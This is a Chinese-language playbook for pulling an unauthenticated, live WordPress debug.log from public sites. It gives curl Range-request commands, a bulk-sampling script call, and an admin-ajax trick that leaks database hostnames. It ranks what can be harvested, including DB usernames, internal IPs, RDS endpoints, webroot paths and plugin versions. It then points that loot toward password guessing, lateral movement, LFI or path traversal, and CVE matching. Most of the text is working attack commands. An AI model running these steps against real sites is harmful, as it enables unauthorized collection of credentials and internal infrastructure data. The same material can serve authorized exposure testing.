# WordPress /wp-content/debug.log 未鉴权可读（活日志）复现手册

## 适用面
WordPress 打开 `WP_DEBUG` + `WP_DEBUG_LOG` 后，PHP 报错持续写入
`wp-content/debug.log`。它是**普通静态文件**，若 nginx/Apache 未对该路径加 deny 规则，
任何人零凭据即可读取，且支持 HTTP Range —— 文件到几百 MB/GB 也能分块全量取回。
单体价值在"**活**日志"：时间戳是当天的，说明还在写，里面的路径/主机名/账号都是现行有效的。

## 前置
- 零账号零 Cookie，公网可达即可
- `curl` 必须 `--noproxy '*'` 直连（经 mitm 代理可能被改写）
- 必须带 `Accept-Encoding: identity`，否则服务端 gzip 会让 `content-range` 与实际字节错位

## 三步判定（缺一不可）

### 1) 首字节 + 总长（一发定性）
```bash
H='https://<host>'
curl -sS -k --noproxy '*' -H 'Range: bytes=0-1023' -H 'Accept-Encoding: identity' -D - \
     "$H/wp-content/debug.log" | head -40
```
命中：`HTTP/2 206` + `content-range: bytes 0-1023/<total>` + 正文是 PHP 报错行
（形如 `[03-Feb-2023 12:22:28 UTC] PHP Fatal error: ... in /var/www/.../file.php:100`）。

### 2) 取尾部 64KB → 证明"活日志"并捞最新敏感项
```bash
TOTAL=<content-range 里的 total>
curl -sS -k --noproxy '*' -H "Range: bytes=$((TOTAL-65536))-$((TOTAL-1))" \
     -H 'Accept-Encoding: identity' "$H/wp-content/debug.log" -o tail.bin
```
判据：尾部含**当天**时间戳的报错行。高价值行举例（结构，值已脱敏）：
```
[<date>] PHP Warning:  mysqli_real_connect(): (HY000/1045): Access denied for user
  '<dbuser>'@'<10.x.x.x>' (using password: YES) in <webroot>/wp-includes/class-wpdb.php on line 2019
```
一行同时给出 **DB 用户名 + 内网出口 IP + webroot**。

### 3) 抽样中段 3–4 个偏移 → 证明无鉴权/无限速、可全量离线索引
```bash
for off in 245656631 500000000 780000000; do
  curl -sS -k --noproxy '*' -o /dev/null -w "$off -> %{http_code} %{size_download}\n" \
    -H "Range: bytes=$off-$((off+4095))" -H 'Accept-Encoding: identity' "$H/wp-content/debug.log"
done
# 期望：每个都 206 + 4KB，正文均为可读 PHP 报错，无 403/429
```

## 分块全量拉取（可离线索引）
```bash
python3 wp_debug_log_grid_scan.py "$H/wp-content/debug.log"
```
策略：前 1/4 每 1MB 取 64KB，其余每 4MB 取 16KB，带 3 次重试与 403/429 计数。
（实测 901MB 的文件，约 420 块 / 17MB 样本即可覆盖关键段，无需真拉全量。）

## 从日志里能拿什么（按价值排序）
1. **DB 用户名 + 内网出口 IP**（`HY000/1045` 连接失败行）→ 弱口令验证 / 横向定位
2. **DB 主机名**（RDS endpoint、内网 DNS 名）→ 内网拓扑与服务归属（云厂商/区域）
3. **webroot 绝对路径** → 喂给 LFI、任意文件写、路径穿越、备份文件猜测
4. **插件/主题清单与版本**（堆栈里的 `wp-content/plugins/<slug>/...`）→ 直接进 CVE 匹配
5. **业务时序**（谁在何时访问哪个接口报错）→ 判断站点是否活、哪些接口在被用
6. 偶发：第三方插件把请求参数、SMTP 口令、SQL 片段打进堆栈

## 旁证（第二个泄露面）
匿名 `POST /wp-admin/admin-ajax.php` 带一个不存在的 action，在 DB 连接异常时会返回
WordPress 原生错误页，正文直接写出 DB 主机名：
```
Error establishing a database connection ... contact with the database server at
<db>.<id>.<region>.rds.amazonaws.com could not be established.
```
与 debug.log 互相印证，且这条通常更容易触发（不依赖日志文件权限）。

## 常见失败原因
- 直接 GET 全文件 → 几百 MB 卡死/超时，必须用 Range
- 忘加 `Accept-Encoding: identity` → 服务端 gzip，content-range 与正文错位，误判"内容不可读"
- 走代理 → 被改写/挡
- `404`：debug.log 不存在（WP_DEBUG_LOG 未开）或已被 deny；`403`：有 deny 规则
- `200` 但正文是 HTML：命中了 SPA 兜底/软 404 —— 看 `content-type` 与首行是否 PHP 时间戳，别看状态码就下结论
- 只读 200 不看 `content-range`：Range 未生效时分不清"整文件"和"片段"
- CDN 前置时先确认命中的是源站静态层而非边缘缓存（比对 `cf-ray` 与 `last-modified` 是否随请求变化）